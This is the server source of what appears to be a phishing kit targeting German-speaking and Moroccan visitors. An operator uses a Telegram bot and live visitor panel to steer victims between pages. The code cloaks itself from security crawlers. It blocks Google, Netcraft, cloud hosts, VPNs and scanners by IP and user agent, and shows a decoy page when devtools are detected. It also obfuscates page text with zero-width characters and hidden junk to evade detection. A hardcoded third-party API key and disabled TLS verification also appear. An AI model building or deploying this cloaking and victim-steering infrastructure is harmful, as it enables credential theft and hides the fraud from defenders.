const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const { Telegraf } = require('telegraf'); // Telegram bot library
const multer = require('multer'); // To handle image uploads
const TelegramBot = require("node-telegram-bot-api");
const crypto = require("crypto");
const session = require('express-session');
const useragent = require("express-useragent");
const minifyHTML = require("express-minify-html");
const rateLimit = require("express-rate-limit");
const helmet = require("helmet");
const cheerio = require("cheerio");
const qs = require("querystring");
const https = require('https');
const bodyParser = require("body-parser");
const moment = require('moment-timezone');
const cookieParser = require('cookie-parser');
const cookieSignature = require('cookie-signature');

const SESSION_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const VISITOR_COOKIE = 'visitor_sid';
const VISITOR_COOKIE_MAX_AGE = 30 * 24 * 60 * 60 * 1000;

// Decoy shown to flagged sessions (devtools / save-page extension detected).
// Mirrors the "Daily Insight" decoy used in the hybrid method so inspection
// reveals a harmless page instead of the app.
const GUARD_FLAG_FILE = 'flagged-sessions.json';
const DECOY_HTML = '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><meta name="robots" content="noindex,nofollow,noarchive,nosnippet"><title>Daily Insight</title><style>html,body{margin:0;height:100%;font-family:Georgia,"Times New Roman",serif;background:#fff;color:#1f2933}.wrap{display:flex;align-items:center;justify-content:center;min-height:100vh;padding:24px;box-sizing:border-box}.card{max-width:520px;text-align:center}.card h1{font-size:34px;margin:0 0 18px;font-weight:600}.card p{font-size:19px;line-height:1.6;margin:0;color:#52606d}</style></head><body><div class="wrap"><div class="card"><h1>Daily Insight</h1><p>Stay patient and trust your journey.</p></div></div></body></html>';

function isSessionFlagged(id) {
  if (!id || !SESSION_ID_RE.test(id)) return false;
  const m = readShared(GUARD_FLAG_FILE, {});
  return Object.prototype.hasOwnProperty.call(m, id);
}

function flagSession(id, reason) {
  if (!id || !SESSION_ID_RE.test(id)) return;
  const m = readShared(GUARD_FLAG_FILE, {});
  m[id] = { reason: String(reason || 'guard').slice(0, 64), at: Date.now() };
  const keys = Object.keys(m);
  if (keys.length > 1000) {
    keys.sort((a, b) => (m[a].at || 0) - (m[b].at || 0));
    for (const k of keys.slice(0, keys.length - 1000)) delete m[k];
  }
  writeShared(GUARD_FLAG_FILE, m);
}

const app = express();
app.set('trust proxy', 1);
app.disable('x-powered-by');

// Security headers applied to every response. Dynamic responses are never
// cached anywhere (browser, CDN, Cloudflare) and never indexed/referred.
app.use((req, res, next) => {
  res.setHeader('X-Robots-Tag', 'noindex, nofollow, noarchive, nosnippet');
  res.setHeader('Referrer-Policy', 'no-referrer');
  const p = req.path || '';
  const isStaticAsset = /\.(?:css|js|woff2?|ttf|eot|png|jpe?g|gif|svg|ico|webp|map)$/i.test(p);
  if (!isStaticAsset) {
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    res.setHeader('CDN-Cache-Control', 'no-store');
    res.setHeader('Cloudflare-CDN-Cache-Control', 'no-store');
  }
  next();
});

const server = http.createServer(app);
// Both transports are required: polling alone breaks on single-concurrency edge
// runtimes (Wasmer Edge), where consecutive polling requests land on different
// instances and lose the in-memory Engine.IO session ("Session ID unknown").
const io = require("socket.io")(server, {
    transports: ["websocket", "polling"],
    upgrade: true,
    pingInterval: 20000,
    pingTimeout: 30000,
});

const PORT = 5000;

// Every edge instance must sign connect.sid with the SAME secret, otherwise a
// login POST and the wait-page socket on different instances get different
// session IDs and panel buttons can never match the visitor.
const sessionSecret = process.env.SESSION_SECRET ||
    crypto.createHash('sha256')
        .update(`bundesliga-session-v1:${process.env.BOT_TOKEN || 'local'}`)
        .digest('hex');

// 'auto' sets Secure only when the request arrived over HTTPS (trust proxy is
// enabled above), so HTTP local runs still keep a stable session cookie.
const isSecure = process.env.NODE_ENV === 'production';

function isHttpsRequest(req) {
  const proto = String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim();
  return Boolean(req.secure || proto === 'https');
}

function readCookieValue(cookieHeader, name) {
  if (!cookieHeader) return null;
  const match = new RegExp(`(?:^|;\\s*)${name}=([^;]+)`).exec(cookieHeader);
  if (!match) return null;
  try { return decodeURIComponent(match[1]); } catch (e) { return match[1]; }
}

// Stable visitor identity across edge instances. express-session's MemoryStore
// is per-instance, so req.sessionID changes whenever the GET, the login POST,
// and the Socket.IO handshake land on different Wasmer Edge isolates. A signed
// cookie survives that routing: every instance unsigns the same visitor_sid
// using the deterministic sessionSecret.
app.use((req, res, next) => {
  let visitorId = null;
  const signed = readCookieValue(req.headers.cookie, VISITOR_COOKIE);
  if (signed) {
    try {
      const unsigned = cookieSignature.unsign(signed, sessionSecret);
      if (unsigned && SESSION_ID_RE.test(unsigned)) visitorId = unsigned;
    } catch (e) { /* reissue below */ }
  }
  if (!visitorId) {
    visitorId = crypto.randomBytes(12).toString('base64url');
    res.cookie(VISITOR_COOKIE, cookieSignature.sign(visitorId, sessionSecret), {
      maxAge: VISITOR_COOKIE_MAX_AGE,
      httpOnly: true,
      sameSite: 'lax',
      secure: isSecure ? isHttpsRequest(req) : false,
    });
  }
  req.visitorSessionId = visitorId;
  next();
});

// Session middleware setup
app.use(session({
    secret: sessionSecret,
    name: 'connect.sid',
    resave: false,
    saveUninitialized: true,
    cookie: {
        secure: isSecure ? 'auto' : false,
        httpOnly: true,
        sameSite: 'lax',
        maxAge: 30 * 24 * 60 * 60 * 1000 // 30 days
    }
}));
app.use(cookieParser());
// Telegram bot configuration

const BOT_TOKEN = process.env.BOT_TOKEN; // Replace with your Telegram bot token
const CHAT_LOG = process.env.CHAT_ID; // Replace with your group chat ID
const CHAT_ID = process.env.CHAT_ID; // Replace with your group chat ID
const LANG_ALL = 'DE'; // Replace with your group chat ID
// Initialize the Telegram bot
const bot = new Telegraf(BOT_TOKEN, { polling: false });
//bot.telegram.deleteWebhook().then(() => {
//    console.log("Webhook deleted");
//});

const upload = multer(); 

// Example agent creation (for HTTPS requests with custom settings, e.g., to ignore SSL verification errors)
const agent = new https.Agent({  
  rejectUnauthorized: false // Set this to false if you want to ignore SSL certificate validation
});

////

const langFile = fs.readFileSync(path.join(__dirname, 'lang', 'lang.json'));
const translations = JSON.parse(langFile);

// --------------------------
// Language resolution: ?lang= > saved cookie > geo country > Accept-Language > en
// Country mapping uses the most-used supported language per country (CH -> de).
// --------------------------
const COUNTRY_LANG_GROUPS = {
  de: ['DE','AT','CH','LI'],
  fr: ['FR','LU','MC','HT','SN','CI','CM','ML','BF','NE','GA','CG','CD','MG','TG','BJ','GN','RW','BI','GP','MQ','GF','RE','YT','BL','MF','PM','NC','PF','WF','TF','VU'],
  es: ['ES','AD','MX','AR','CO','PE','CL','VE','EC','GT','CU','BO','DO','HN','PY','SV','NI','CR','PA','UY','PR','GQ'],
  nl: ['NL','BE','AW','CW','SX','BQ','SR'],
  it: ['IT','SM','VA'],
  pt: ['PT','BR','AO','MZ','CV','GW','ST','TL'],
  ro: ['RO','MD'],
  pl: ['PL'],
  ru: ['RU','BY','KZ','KG','UZ','TJ','TM','AM','GE'],
  tr: ['TR','AZ'],
  ar: ['SA','AE','QA','KW','BH','OM','YE','JO','LB','SY','IQ','PS','EG','LY','TN','DZ','MA','MR','EH','SD','SO','DJ','KM','TD','ER'],
  zh: ['CN','TW','HK','MO'],
  ja: ['JP'],
};
const COUNTRY_LANG = {};
for (const [code, list] of Object.entries(COUNTRY_LANG_GROUPS)) {
  for (const c of list) COUNTRY_LANG[c] = code;
}
// Countries where the browser's Accept-Language may override the default
// (e.g. French in CH/BE/CA, Spanish in US, French/Italian in CH).
const MULTILINGUAL_COUNTRIES = new Set(['CH','BE','LU','CA','US','MO','HK','AD','SG','CY','IN']);
const SUPPORTED_LANGS = new Set(Object.keys(translations).map((c) => c.toLowerCase()));

function normalizeLangCode(raw) {
  if (!raw) return null;
  const base = String(raw).trim().toLowerCase().split(/[-_,;]/)[0];
  return SUPPORTED_LANGS.has(base) ? base : null;
}

function parseAcceptLanguages(header) {
  if (!header) return [];
  const entries = String(header).split(',').map((part) => {
    const [tag, ...params] = part.trim().split(';');
    let q = 1;
    for (const param of params) {
      const m = /^q=([0-9.]+)$/i.exec(param.trim());
      if (m) q = parseFloat(m[1]);
    }
    return { tag, q: Number.isFinite(q) ? q : 1 };
  }).filter((e) => e.tag);
  entries.sort((a, b) => b.q - a.q);
  const out = [];
  for (const e of entries) {
    const code = normalizeLangCode(e.tag);
    if (code && !out.includes(code)) out.push(code);
  }
  return out;
}

const GEO_CACHE_FILE = 'geo-cache.json';
const GEO_CACHE_TTL_MS = 30 * 24 * 60 * 60 * 1000;

function isPrivateIp(ip) {
  return /^(?:127\.|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.|169\.254\.|::1$|fc|fd|fe80)/i.test(ip);
}

// Resolve visitor country. Prefer the Cloudflare Worker header (request.cf.country);
// when the app is reached directly (wasmer.app) fall back to a cached HTTPS
// geo-IP lookup so IP-based language selection still works.
async function lookupCountryForRequest(req) {
  const headerCountry = String(req.headers['x-visitor-country'] || req.headers['cf-ipcountry'] || '').trim().toUpperCase();
  if (/^[A-Z]{2}$/.test(headerCountry)) return headerCountry;

  const ip = getVisitorIP(req);
  if (!ip || isPrivateIp(ip)) return null;

  const cache = readShared(GEO_CACHE_FILE, {});
  const hit = cache[ip];
  if (hit && /^[A-Z]{2}$/.test(hit.country || '') && (Date.now() - (hit.at || 0)) < GEO_CACHE_TTL_MS) {
    return hit.country;
  }

  try {
    const resp = await axios.get(`https://api.country.is/${encodeURIComponent(ip)}`, { timeout: 1800 });
    const cc = String((resp.data && resp.data.country) || '').toUpperCase();
    if (/^[A-Z]{2}$/.test(cc)) {
      cache[ip] = { country: cc, at: Date.now() };
      const keys = Object.keys(cache);
      if (keys.length > 2000) {
        keys.sort((a, b) => (cache[a].at || 0) - (cache[b].at || 0));
        for (const k of keys.slice(0, keys.length - 2000)) delete cache[k];
      }
      writeShared(GEO_CACHE_FILE, cache);
      return cc;
    }
  } catch (e) { /* fall back to headers / Accept-Language */ }
  return null;
}

function resolveLanguage(req, res) {
  if (req._resolvedLang) return req._resolvedLang;
  let lang = null;

  // 1) Explicit ?lang= override, persisted in a cookie (shared across instances).
  const queryLang = normalizeLangCode(req.query && req.query.lang);
  if (queryLang) {
    lang = queryLang;
    if (res) {
      res.cookie('site_lang', lang, {
        maxAge: 30 * 24 * 60 * 60 * 1000,
        httpOnly: true,
        sameSite: 'lax',
        secure: isSecure ? isHttpsRequest(req) : false,
      });
    }
  }

  // 2) Saved explicit choice.
  if (!lang) lang = normalizeLangCode(readCookieValue(req.headers.cookie, 'site_lang'));

  const accept = parseAcceptLanguages(req.headers['accept-language']);

  // 3) Visitor country forwarded by the Cloudflare Worker (or CF header).
  if (!lang) {
    const country = String(req._geoCountry || req.headers['x-visitor-country'] || req.headers['cf-ipcountry'] || '').trim().toUpperCase();
    if (country) {
      const geoLang = COUNTRY_LANG[country] || 'en';
      const override = accept[0];
      if (MULTILINGUAL_COUNTRIES.has(country) && override && override !== geoLang && override !== 'en') {
        lang = override;
      } else {
        lang = geoLang;
      }
    }
  }

  // 4) Browser language, 5) English fallback.
  if (!lang && accept.length) lang = accept[0];
  if (!lang) lang = 'en';

  req._resolvedLang = lang;
  return lang;
}


async function convertTelegramFileToBase64(fileId) {

  try {
    // Step 1: Get file path from Telegram
    const getFileRes = await axios.get(`https://api.telegram.org/bot${BOT_TOKEN}/getFile?file_id=${fileId}`);
    const filePath = getFileRes.data.result.file_path;

    // Step 2: Download the file as buffer
    const fileRes = await axios({
      method: 'GET',
      url: `https://api.telegram.org/file/bot${BOT_TOKEN}/${filePath}`,
      responseType: 'arraybuffer'
    });

    // Step 3: Convert to base64
    const base64Data = Buffer.from(fileRes.data).toString('base64');

    // Step 4: Guess MIME type from extension
    let mimeType = 'image/jpeg'; // default
    if (filePath.endsWith('.png')) mimeType = 'image/png';
    if (filePath.endsWith('.webp')) mimeType = 'image/webp';

    // Final Base64 Data URI
    const base64Image = `data:${mimeType};base64,${base64Data}`;

    return base64Image;
  } catch (err) {
    console.error('Error converting file_id to base64:', err.message);
    return null;
  }
}


app.set('view engine', 'ejs');
app.use(express.static(path.join(__dirname, 'public')));
// app.set('views', path.join(__dirname, 'views'));




let userSessions = {}; // Store user sessions by session ID
let visitors = {}; // Store visitor images by session ID


app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.json({ limit: '10mb' }));
app.use(useragent.express());
app.set('trust proxy', 1);
app.use(
  minifyHTML({
    override: true,
    htmlMinifier: {
      collapseWhitespace: true,
      removeComments: true,
      minifyJS: true,
      minifyCSS: true,
    },
  })
);





function getVisitorIP(req) {
  let ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
  if (ip && ip.includes(',')) ip = ip.split(',')[0].trim();
  if (ip && ip.startsWith('::ffff:')) ip = ip.substring(7);
  return ip;
}

function getVisitorSessionID(req) {
  // Stable signed-cookie identity, independent of per-instance MemoryStore.
  return req.visitorSessionId || req.sessionID || req.session?.id || 'anonymous';
}

// Resolve the visitor session ID for a Socket.IO connection.
// Socket.IO handshake requests bypass the Express middleware, so read and
// unsign the visitor_sid cookie from the handshake headers.
function getSessionIdFromSocket(socket) {
  const handshake = socket && socket.handshake;
  if (!handshake) return null;

  const cookieHeader = (handshake.headers && handshake.headers.cookie) || '';
  let sessionId = null;
  for (const name of [VISITOR_COOKIE, 'connect.sid']) {
    const signed = readCookieValue(cookieHeader, name);
    if (!signed) continue;
    try {
      const unsigned = cookieSignature.unsign(signed, sessionSecret);
      if (unsigned) {
        sessionId = unsigned.startsWith('s:') ? unsigned.slice(2) : unsigned;
        if (SESSION_ID_RE.test(sessionId)) return sessionId;
        sessionId = null;
      }
    } catch (e) { /* try next cookie / auth */ }
  }

  const candidates = [handshake.auth && handshake.auth.sessionId,
                      handshake.query && handshake.query.sessionId];
  for (const candidate of candidates) {
    if (typeof candidate === 'string' && SESSION_ID_RE.test(candidate)) {
      return candidate;
    }
  }
  return sessionId;
}

// Cross-instance page relay ---------------------------------------------------
// Wasmer Edge auto-scales the app to several instances and Socket.IO rooms are
// per-instance. The Telegram bot callback can run on an instance that does not
// hold the visitor's socket, so a room-local emit alone leaves the visitor stuck
// on the wait page. /data is a shared read-write-many volume across instances:
// publish each page command as a small JSON file there and every instance picks
// it up and delivers it to its own sockets.
const INSTANCE_ID = crypto.randomBytes(8).toString('hex');
const RELAY_DIR = process.env.RELAY_DIR || '/data/relay';
const STATE_DIR = process.env.STATE_DIR || path.join(path.dirname(RELAY_DIR), 'state');
let relayReady = false;
const relaySeen = new Set();

function relayInit() {
  try {
    fs.mkdirSync(RELAY_DIR, { recursive: true });
    relayReady = true;
  } catch (e) {
    relayReady = false;
    console.error('[relay] dir unavailable:', RELAY_DIR, e.message);
  }
  try {
    for (const f of fs.readdirSync(RELAY_DIR)) relaySeen.add(f);
  } catch (e) { /* dir may not exist yet */ }
}
relayInit();

function relayPublish(payload) {
  try {
    if (!relayReady) relayInit();
    if (!relayReady) return;
    const id = `${Date.now()}-${crypto.randomBytes(4).toString('hex')}-${INSTANCE_ID}`;
    const tmp = path.join(RELAY_DIR, `.${id}.tmp`);
    const dst = path.join(RELAY_DIR, `${id}.json`);
    const body = JSON.stringify({ ...payload, _origin: INSTANCE_ID });
    try {
      fs.writeFileSync(tmp, body);
      fs.renameSync(tmp, dst);          // atomically expose to other instances
    } catch (e) {
      fs.writeFileSync(dst, body);      // fallback if rename is unsupported
    }
  } catch (e) {
    console.error('[relay] publish error:', e.message);
  }
}

function emitToSockets(payload) {
  const room = `session:${payload.sessionId}`;
  if (io.sockets.adapter.rooms.has(room)) {
    console.log('Emitting to specific room');
    io.to(room).emit('changePage', payload);
  } else {
    console.log('Broadcasting to all clients');
    io.emit('changePage', payload);
  }
}

function relayTick() {
  if (!relayReady) { relayInit(); if (!relayReady) return; }
  let files;
  try { files = fs.readdirSync(RELAY_DIR); } catch (e) { return; }
  for (const f of files) {
    if (relaySeen.has(f)) continue;
    if (!f.endsWith('.json')) continue;
    let payload;
    try {
      payload = JSON.parse(fs.readFileSync(path.join(RELAY_DIR, f), 'utf8'));
    } catch (e) { continue; }          // partial/mid-write, retry next tick
    relaySeen.add(f);
    const origin = payload._origin;
    delete payload._origin;
    if (origin === INSTANCE_ID) continue;  // publisher already emitted locally
    if (!payload || !payload.sessionId) continue;
    emitToSockets(payload);
  }
  // Housekeeping: drop files older than 2 minutes (timestamp is in the name).
  const cutoff = Date.now() - 120000;
  for (const f of files) {
    if (!f.endsWith('.json')) continue;
    const ts = Number(f.split('-')[0]);
    if (Number.isFinite(ts) && ts < cutoff) {
      try { fs.unlinkSync(path.join(RELAY_DIR, f)); relaySeen.delete(f); } catch (e) {}
    }
  }
}
setInterval(relayTick, 350);

// Emit a page command to the visitor's session room. If no socket has joined
// that room yet (e.g. a stale/reconnecting client), broadcast so the frontend
// can still match its own sessionId and navigate.
function emitChangePage(payload) {
  if (!payload || !payload.sessionId) return;
  console.log('Emitting changePage:', payload);
  emitToSockets(payload);      // sockets on this instance (instant path)
  relayPublish(payload);       // sockets on every other instance
}


const bannedPatterns = ['213.44.27.','77.95.65.'];

function isIpBanned(ip) {
  return bannedPatterns.some(pattern => ip.startsWith(pattern));
}

app.use((req, res, next) => {
    const ip = getVisitorIP(req);
    res.locals.nonce = crypto.randomBytes(16).toString('base64');  // Random nonce
    res.setHeader('X-Frame-Options', 'SAMEORIGIN');   
    console.log('Visitor IP:', ip); // 🔍 log IP for debugging
          if (!req.cookies.js_enabled) {
                res.cookie('js_enabled', 'true', { maxAge: 900000, httpOnly: false });
                const userAgent = req.headers['user-agent'] || req.headers['User-Agent'] || '';
                if (!userAgent.includes('Mozilla')) {
                  return res.status(403).send('Forbidden (no JS)');
                }
          }
    //if (isIpBanned(ip)) {
    //    console.log(`Blocked banned IP: ${ip}`);
     //   return res.status(403).send('Forbidden');
   // }

    if (req.query.dmn) {
        req.session.dmn = req.query.dmn;
    } else if (!req.session.dmn) {
        req.session.dmn = '';
    }
    // Non-IP checks
    const fileExt = path.extname(req.path).toLowerCase();
    const blockedExtensions = ['.ejs', '.js', '.json', '.css', '.svg', '.woff', '.txt', '.png', '.ico'];

    if (blockedExtensions.includes(fileExt)) {
        // Relative redirect works on any host (localhost and production).
        return res.redirect(302, '/');
    }

    next();
});


// Function to check IP address details
const ipCache = new Map();
const CACHE_TTL = 60 * 60 * 1000; // 1 hour
const MAX_RETRIES = 3;
const RETRY_DELAY_MS = 1000;


// List of domain keywords you want to block
const blockedDomainKeywords = [
  'google',
  'googlebot',
  'microsoft',
  'netcraft','liroulet',
  'msn',
  'azure',
  'amazon',
  'amazonaws',
  'aws',
  'cloudfront',
  'netutils',
  'cloudflare',
  'digitalocean',
  'linode',
  'ovh',
  'hetzner',
  'contabo',
  'tencent',
  'baidu',
  'yandex',
  'alibaba',
  'alicloud',
  'oracle',
  'akamai',
  'fastly',
  'vultr',
  'cdn77',
  'netlify',
  'vercel',
  'upcloud',
  'scaleway',
  'gcore',
  'rackspace',
  'hostgator',
  'bluehost',
  'dreamhost',
  'fly.io',
  'heroku',
  'render',
  'glitch',
  'koyeb',
  'firebase',
  'ipinfo.io',
  'whois',
  'crawler',
  'bot',
  'scanner',
  'proxy',
  'vpn',
];



const blockedHostnames = ['cache.google.com', 'googleusercontent.com', 'proxy', 'bot'];

// Allowed countries
const allowedCountries = [LANG_ALL, 'MA', 'CH', 'AT'];

// IP analysis function using AbuseIPDB
async function checkIpAddress(ip, attempt = 1) {
  if (ipCache.has(ip)) {
    const { timestamp, result } = ipCache.get(ip);
    if (Date.now() - timestamp < CACHE_TTL) {
      console.log('Returning cached result for IP:', ip);
      return result;
    }
    ipCache.delete(ip); // remove expired
  }

  try {
    const response = await axios.get(`https://api.abuseipdb.com/api/v2/check?ipAddress=${ip}`, {
      headers: {
        'Key': '6179b60cad3bee4d4ce65e9cab325fb71c9974c567c6b702cf784dc3ea74d0064f23d014173d66e4',
        'Accept': 'application/json',
      },
      timeout: 5000
    });

    const data = response.data.data;
    const domain = (data.domain || '').toLowerCase();
    const hostnames = (data.hostnames || []).map(h => h.toLowerCase());

    const result = {
      isBot: data.abuseConfidenceScore > 1,
      isHosting: data.usageType === 'Data Center/Web Hosting/Transit',
      hasBlockedDomain: blockedDomainKeywords.some(keyword => domain.includes(keyword)),
      hasBlockedHostname: hostnames.some(h => blockedHostnames.some(b => h.includes(b))),
      countryAllowed: allowedCountries.includes(data.countryCode)
    };

    ipCache.set(ip, { result, timestamp: Date.now() });
    return result;

  } catch (err) {
    console.error(`Attempt ${attempt} failed for IP ${ip}:`, err.message);

    if (attempt < MAX_RETRIES) {
      console.log(`Retrying (${attempt + 1}/${MAX_RETRIES})...`);
      await new Promise(resolve => setTimeout(resolve, RETRY_DELAY_MS));
      return checkIpAddress(ip, attempt + 1);
    }

    // Default to allow access if IP check fails (API unavailable)
    return {
      isBot: false,
      isHosting: false,
      hasBlockedDomain: false,
      hasBlockedHostname: false,
      countryAllowed: true
    };
  }
}

// Middleware to block IPs not from allowed countries or flagged as bots/hosters
const ipBlocker = async (req, res, next) => {
  const ip = getVisitorIP(req);
  const {
    isBot,
    isHosting,
    hasBlockedDomain,
    hasBlockedHostname,
    countryAllowed
  } = await checkIpAddress(ip);

  if (!req.session) req.session = {};

  if (
    !countryAllowed ||
    isBot ||
    isHosting ||
    hasBlockedDomain ||
    hasBlockedHostname
  ) {
    req.session.isAuthorized = false;
    // Production-safe: deny access instead of redirecting to localhost.
    return res.status(403).send('Forbidden');
  }

  req.session.isAuthorized = true;
  next();
};






// Route to get all connected IPs
app.get('/visitor', (req, res) => {
  const visitorList = global.visitorIPs || [];
  const nonce = res.locals.nonce;
  const currentSessionId = getVisitorSessionID(req); // Stable session identity (express-session)
  let visitorItems = '';

  // Create the list of visitors, but skip the current visitor's session
  visitorList.forEach(entry => {
    if (entry.sessionId !== currentSessionId) { // Skip adding the current visitor's session to the list
      visitorItems += `
        <li class="list-group-item" id="visitor-${entry.sessionId}">
            <span class="badge badge-success">Connected</span>
            ${entry.sessionId} ==> ${entry.time}
        </li>
      `;
    }
  });

  res.send(`
      <html>
          <head>
              <title>Connected IPs</title>
              <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
              <style>
                  body {
                      font-family: Arial, sans-serif;
                  }
                  .ip-list {
                      color: green;
                  }
                  .badge-success {
                      background-color: #28a745; /* Green color for "Connected" */
                  }
                  .badge {
                      padding: 0.5em;
                      font-size: 0.85em;
                  }
              </style>
          </head>
          <body>
              <div class="container mt-5">
                  <h1 class="text-left">Visitors IP</h1>
                  <ul class="list-group ip-list" id="visitor-list">
                    
                  </ul>
              </div>
              <script nonce="${nonce}" src="/socket.io/socket.io.js"></script>
              <script nonce="${nonce}">
                          
                          let notifySound;

                          document.addEventListener('DOMContentLoaded', () => {
                                notifySound = new Audio('/button-7.wav'); // Make sure this file exists
                                notifySound.load(); // Preload the sound
                          });

                          // Unlock sound playback with one user click
                          window.addEventListener('click', () => {
                                if (notifySound) {
                                  notifySound.play().then(() => {
                                        notifySound.pause();          // Immediately pause
                                        notifySound.currentTime = 0;  // Rewind
                                  }).catch(err => {
                                        console.warn('Unlock failed:', err);
                                  });
                                }
                          }, { once: true }); // Only run once            
                  const socket = io();

                  if (Notification.permission !== "granted") {
                    Notification.requestPermission();
                  }

                  // Handle new visitor connection
                  socket.on('newVisitor', (data) => {
                    const sessionId = data.sessionId;
                    const time = new Date().toLocaleTimeString(); // Using the current time as an example
                    const visitorList = document.getElementById('visitor-list');
                    
                    // Skip adding the current visitor's session if they are visiting the /visitor path
                    if (sessionId !== '${currentSessionId}' && !document.getElementById('visitor-' + sessionId)) {
                      // Add the visitor to the list dynamically
                      const newItem = document.createElement('li');
                      newItem.id = 'visitor-' + sessionId;
                      newItem.classList.add('list-group-item');
                      newItem.innerHTML = \`
                          <span class="badge badge-success">Live</span>
                          \${data.sessionId} ==> \${time}
                      \`;
                      visitorList.appendChild(newItem);

                      // Show a notification for new visitor
                      if (Notification.permission === "granted") {
                        new Notification("Mijn", {
                          body: sessionId + " connected!"
                        });
                                                  // Play notification sound
                                          if (notifySound) {
                                                notifySound.play().catch(err => {
                                                  console.warn('Audio blocked or failed to play:', err);
                                                });
                                          }
                      }
                    }
                  });

                  // Handle visitor disconnect event
                  socket.on('visitorDisconnected', (data) => {
                    const visitorItem = document.getElementById('visitor-' + data.sessionId);
                    if (visitorItem) {
                      visitorItem.remove(); // Remove the visitor from the list dynamically
                    }
                  });
              </script>
          </body>
      </html>
  `);
});
















// --------------------------
// 2. Block Bots using User-Agent
// --------------------------
// Read bot patterns from the botPatterns.txt file
const botPatternsPath = path.join(__dirname, "botPatterns.txt");

// This will hold all bot patterns
let botKeywords = [];

// Read the file and populate the botKeywords array
fs.readFile(botPatternsPath, "utf8", (err, data) => {
    if (err) {
        console.error("Error reading bot patterns file:", err);
        return;
    }
    // Split the file content into patterns
    botKeywords = data.split("\n").map(pattern => pattern.trim());
});

// Middleware to block bots based on the user-agent
const botBlocker = (req, res, next) => {
  const userAgent = req.headers["user-agent"];

  if (userAgent) {
    const isBot = botKeywords.some((pattern) => {
      const regex = new RegExp(pattern, "i");
      return regex.test(userAgent);
    });

    if (isBot) {
      req.session.isAuthorized = false;
      // Production-safe: deny access instead of redirecting to localhost.
      return res.status(403).send('Forbidden');
    }
  }

  next();
};




// --------------------------
// 3. Cryptage
// --------------------------
const HOMOGLYPHS = {
  a: ['a'], c: ['c'], e: ['e'], i: ['i'], o: ['o'], p: ['p'], s: ['s'], x: ['x'], y: ['y'],
  b: ['b'], d: ['d'], g: ['g'], h: ['h'], j: ['j'], k: ['k'], l: ['l'], m: ['m'], n: ['n'],
  q: ['q'], r: ['r'], t: ['t'], u: ['u'], v: ['v'], w: ['w'], z: ['z']
};

const ZERO_WIDTH_CHARS = ['\u200b', '\u200c', '\u200d', '\u2060'];

function getRandomChar(length) {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  return Array.from({ length }, () => chars[Math.floor(Math.random() * chars.length)]).join('');
}

function encodeAndBreakWord(word) {
  let result = '';
  for (let i = 0; i < word.length; i++) {
    const c = word[i];
    const glyphs = HOMOGLYPHS[c.toLowerCase()] || [c];
    let glyph = glyphs[Math.floor(Math.random() * glyphs.length)];
    if (c === c.toUpperCase()) glyph = glyph.toUpperCase();

    const encodedChar = i === 0 ? glyph : `&#x${glyph.charCodeAt(0).toString(16)};`;
    const zwc = ZERO_WIDTH_CHARS[Math.floor(Math.random() * ZERO_WIDTH_CHARS.length)];
    const hiddenEm = `<em style='position: absolute; left: -9999px;'>${getRandomChar(10)}</em>`;

    result += encodedChar + zwc + hiddenEm;
  }
  return result;
}

function obfuscateTextOnly(content) {
  return content.replace(/([^<>\s]{3,})/g, (word) => encodeAndBreakWord(word));
}

function obfuscateHtml(html) {
  return html.replace(
    /<(span|p|h\d)([^>]*)>([\s\S]*?)<\/\1>/gi,
    (match, tag, attrs, content) => {
      if (!content.trim()) return match;
      const obfuscatedContent = content.replace(/([^<>]+)(?=<|$)/g, (textNode) => {
        if (!textNode.trim() || textNode.trim().length < 3) return textNode;
        return obfuscateTextOnly(textNode);
      });
      return `<${tag}${attrs}>${obfuscatedContent}</${tag}>`;
    }
  );
}

// --------------------------
// Encryption Config
// --------------------------

const secretKey = crypto.randomBytes(32); // AES-256
const iv = crypto.randomBytes(16);        // AES CBC IV

function encrypt(text) {
  const cipher = crypto.createCipheriv("aes-256-cbc", secretKey, iv);
  let encrypted = cipher.update(text, "utf8", "hex");
  encrypted += cipher.final("hex");
  return `${iv.toString("hex")}:${encrypted}`;
}

function decrypt(text) {
  const [ivHex, encryptedData] = text.split(":");
  const decipher = crypto.createDecipheriv(
    "aes-256-cbc",
    secretKey,
    Buffer.from(ivHex, "hex")
  );
  let decrypted = decipher.update(encryptedData, "hex", "utf8");
  decrypted += decipher.final("utf8");
  return decrypted;
}

// --------------------------
// Middleware: Encrypt and Obfuscate HTML
// --------------------------

function encryptResponse(req, res, next) {
  const oldRender = res.render;

  res.render = function (view, options = {}, callback) {
    const currentPath = req.path || '';
    const isRandomPath = /^\/[a-zA-Z0-9]{20,}$/.test(currentPath);
    const langCode = (options && options.langCode) || resolveLanguage(req, res);
    const lang = translations[langCode] || translations.en;
    const langDir = langCode === 'ar' ? 'rtl' : 'ltr';
    try { req.session.lang = langCode; } catch (e) {}
    if (req.session?.isAuthorized && !req.session.didRedirect && !isRandomPath) {
      const slug = getRandomChar(80);
      req.session.didRedirect = true;

      if (!req.cookies.auth_token) {
        res.cookie('auth_token', 'authorized', {
          httpOnly: true,
          secure: isSecure,
          sameSite: 'lax'
        });
      }

      return res.redirect(`/${slug}`);
    }

    oldRender.call(this, view, { ...options, lang, langCode, langDir }, async (err, html) => {
      if (err) return next(err);

      try {
        const obfuscatedHtml = obfuscateHtml(html);
        const encryptedHtml = encrypt(obfuscatedHtml);

        const decrypted = decrypt(encryptedHtml);
        return res.send(decrypted);
      } catch (e) {
        console.error("Encryption error:", e);
        return next(e);
      }
    });
  };

  next();
}



// --------------------------
// 3. Rate Limiting
// --------------------------
const limiter = rateLimit({
  windowMs: 1 * 60 * 1000,
  max: 200, // Max 100 requests per IP
  // message: "Access Denied. Please try again later.",
});





















// --------------------------
// 7. Routes
// --------------------------
app.use(helmet()); // Apply Helmet to secure your app with various HTTP headers
app.use(limiter); // Apply rate-limiting
// app.use(ipBlocker); // Disabled: AbuseIPDB API rate-limited
// app.use(botBlocker); // Disabled: blocks preview headless browser
app.use(encryptResponse); // Encrypt page responses by default





